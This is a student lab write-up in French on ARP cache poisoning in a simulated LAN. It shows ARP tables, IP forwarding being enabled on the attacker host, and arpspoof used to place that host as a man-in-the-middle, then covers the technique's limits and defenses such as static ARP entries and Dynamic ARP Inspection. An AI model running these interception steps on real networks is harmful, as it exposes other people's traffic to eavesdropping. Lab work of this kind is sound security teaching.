## Schéma du réseau

<img width="820" height="420" alt="20250924_16h55m13s_grim" src="https://github.com/user-attachments/assets/3bc1dfdd-af0b-41f0-9d72-5f7cd3aaa2d8" />

Comme représenté sur ce schéma, le réseau employé dans le cadre de ce labo simule un réseau local simple, connectant une machine utilisateur à Internet. Une machine malveillante (RED-01) est parvenue à accéder au réseau local par le biais du switch. Les configurations des dispositifs sont disponibles ici.

## Fonctionnement

L'ARP Cache Poisoning se base sur l'envoi de fausses informations ARP, c'est-à-dire des mappings IP-MAC erronés. Étant donné que par défaut, les équipements réseaux font confiance à toutes les trames ARP. Il est donc très facile pour une machine malveillante d'envoyer des trames ARP en se faisant passer pour d'autres machines (dans ce cas-ci, le client IT-01 et la passerelle par défaut RT-01). Lorsque le client voudra consulter l'extérieur, il consultera sa table ARP pour adresser la trame à sa passerelle par défaut. Malheureusement pour lui, il introduira l'adresse MAC de l'attaquant. Le switch n'aura plus qu'a lui transmettre le paquet, et l'attaquant peut désormais intercepter le trafic, et le relancer vers la vraie passerelle s'il le souhaite. Il se passe la même chose lorsque le routeur souhaite contacter le réseau interne.

## Questions

> 1. Vérifiez la connectivité de IT-01 et de RED-01 en générant du trafic vers Internet.

```
root@IT-01:~# ping linux.org
PING linux.org (172.67.73.26) 56(84) bytes of data.
64 bytes from 172.67.73.26: icmp_seq=2 ttl=55 time=22.9 ms
64 bytes from 172.67.73.26: icmp_seq=3 ttl=55 time=83.6 ms
64 bytes from 172.67.73.26: icmp_seq=4 ttl=55 time=33.1 ms
64 bytes from 172.67.73.26: icmp_seq=5 ttl=55 time=93.8 ms
```

```
root@RED-01:~# ping linux.org 
PING linux.org (172.67.73.26) 56(84) bytes of data.
64 bytes from 172.67.73.26: icmp_seq=2 ttl=55 time=27.7 ms
64 bytes from 172.67.73.26: icmp_seq=3 ttl=55 time=16.9 ms
64 bytes from 172.67.73.26: icmp_seq=4 ttl=55 time=27.2 ms
64 bytes from 172.67.73.26: icmp_seq=5 ttl=55 time=59.1 ms
```

> 2. Affichez et analysez les tables arp de IT-01, RED-01 et de RT-01.

```
root@IT-01:~# arp -a
? (10.1.0.254) at c2:01:16:4c:00:00 [ether] on eth0
? (10.1.0.100) at 02:42:39:9e:d2:00 [ether] on eth0
```

```
root@RED-01:~# arp -a
? (10.1.0.1) at 02:42:32:bb:44:00 [ether] on eth0
? (10.1.0.254) at c2:01:16:4c:00:00 [ether] on eth0
```

La table ARP deux terminaux dispose des informations de leur voisin ainsi que de celles de la passerelle.

```
RT-01#sh arp
Protocol  Address          Age (min)  Hardware Addr   Type   Interface
Internet  10.1.0.1                1   0242.32bb.4400  ARPA   FastEthernet0/0
Internet  10.1.0.100              4   0242.399e.d200  ARPA   FastEthernet0/0
Internet  10.1.0.254              -   c201.164c.0000  ARPA   FastEthernet0/0
Internet  192.168.122.1           1   5254.0031.25ff  ARPA   FastEthernet0/1
Internet  192.168.122.50          -   c201.164c.0001  ARPA   FastEthernet0/1
```

La table ARP du routeur dispose des informations des terminaux présents sur le réseau local, ainsi que l'adresse lui permettant de sortir du réseau (qui correspond en réalité à l'interface de type bridge de ma machine).

> 3. Dans un fonctionnement standard quel trafic peut être intercepté par un terminal ?

Dans cette configuration, un terminal est supposé ne recevoir que les trames qui lui sont adressées en couche 2. Le switch dispose des adresses MAC de tous les endpoints qui lui sont connectés, et il a pour objectif de forwarder les trames uniquement vers les destinataires. Un terminal pourra intercepter uniquement les trames qui sont destinées à son adresse MAC (à moins qu'il s'agisse d'un broadcast ou multicast).

> 4. Activez l’IPv4 forwarding sur RED-01.

```
root@RED-01:~# sysctl -w net.ipv4.ip_forward=1
net.ipv4.ip_forward = 1
```

L'IP forwarding permettra à la machine RED-01 de se comporter comme un routeur, et donc de continuer la chaine de routage tout en interceptant le trafic.

> 5. Utilisez arpspoof sur RED-01 pour intercepter le trafic entre IT-01 et RT-01.

```
root@RED-01:~# arpspoof -i eth0 -t 10.1.0.1 -r 10.1.0.254
2:42:39:9e:d2:0 2:42:32:bb:44:0 0806 42: arp reply 10.1.0.254 is-at 2:42:39:9e:d2:0
2:42:39:9e:d2:0 c2:1:16:4c:0:0 0806 42: arp reply 10.1.0.1 is-at 2:42:39:9e:d2:0
2:42:39:9e:d2:0 2:42:32:bb:44:0 0806 42: arp reply 10.1.0.254 is-at 2:42:39:9e:d2:0
2:42:39:9e:d2:0 c2:1:16:4c:0:0 0806 42: arp reply 10.1.0.1 is-at 2:42:39:9e:d2:0
...
```

Maintenant qu'`arpspoof` est démarré sur la machine de l'attaquant, nous pouvons observer chez IT-01 que l'IP de sa passerelle par défaut est désormais liée à l'adresse MAC de RED-01. De ce fait, tout le trafic qu'il générera sera intercepté par RED : 

```
root@IT-01:~# arp -a
? (10.1.0.254) at 02:42:39:9e:d2:00 [ether] on eth0
? (10.1.0.100) at 02:42:39:9e:d2:00 [ether] on eth0

root@IT-01:~# ping linux.org
PING linux.org (104.26.14.72) 56(84) bytes of data.
From 10.1.0.100: icmp_seq=2 Redirect Host(New nexthop: 10.1.0.254)
64 bytes from 104.26.14.72: icmp_seq=2 ttl=54 time=27.2 ms
From 10.1.0.100: icmp_seq=3 Redirect Host(New nexthop: 10.1.0.254)
64 bytes from 104.26.14.72: icmp_seq=3 ttl=54 time=26.4 ms
```

Nous observons bien que le trafic est d'abord envoyé chez `10.1.0.100`, qui le redirige ensuite vers la réelle passerelle comme si de rien n'était.

La table ARP de RT-01 a également changé pour associer l'IP d'IT-01 à la MAC de RED-01 : 

```
RT-01#sh arp
Protocol  Address          Age (min)  Hardware Addr   Type   Interface
Internet  10.1.0.1                0   0242.399e.d200  ARPA   FastEthernet0/0
Internet  10.1.0.100              0   0242.399e.d200  ARPA   FastEthernet0/0
Internet  10.1.0.254              -   c201.164c.0000  ARPA   FastEthernet0/0
Internet  192.168.122.1           0   5254.0031.25ff  ARPA   FastEthernet0/1
Internet  192.168.122.50          -   c201.164c.0001  ARPA   FastEthernet0/1
```

RED-01 a maintenant pris le rôle de Man In The Middle et peut écouter l'intégralité des communications entre IT-01 et RT-01. Nous pouvons observer sur la capture ci-dessous qu'IT-01 a effectué un ping vers `linux.org`, ainsi que la requête DNS nécessaire à `1.1.1.1` (résolveur Cloudflare) pour trouver son adresse IP.

<img width="1316" height="297" alt="20250923_15h30m02s_grim" src="https://github.com/user-attachments/assets/45599e80-8d5e-41a8-96b9-3f0d893e3e0f" />

> 6. Comparez les deux types d’empoisonnement.



> 7. Quelles sont les limitations de cette technique ?

Ce type d'attaque peut rencontrer des limites, notamment en termes de portée car il ne peut capter le traffic que sur le lien local. Il est également impossible de déchiffrer les communications chiffrées, ce qui peut atténuer l'impact de cette attaque. De plus, un accès physique initial au réseau n'est pas toujours une tâche aisée.

> 8. Quel type d'attaque est réalisé ici ?

Il s'agit d'une attaque Man In The Middle, car grâce au Spoofing ARP, l'attaquant impersonne la passerelle ou le terminal, afin de récupérer le traffic avant de le relancer vers le destinataire originel.

> 9. Comment se protéger ?

Pour contrer cette attaque, il est possible de créer des tables ARP statiques. Bien que cela puisse être efficace pour des petits réseaux comme dans ce labo, il peut être complexe d'appliquer cette solution aux réseaux de plus grande échelle. Il existe également une fonctionnalité présente sur certains types de switches appelée DAI (Dynamic ARP Inspection) permettant d'analyser les patterns de trames ARP et d'identifier celles qui semblent illégitimes.

Il est également possible de mitiger les risques en utilisant au maximum le chiffrement des communications et en restreignant au mieux possible l'accès physique au réseau.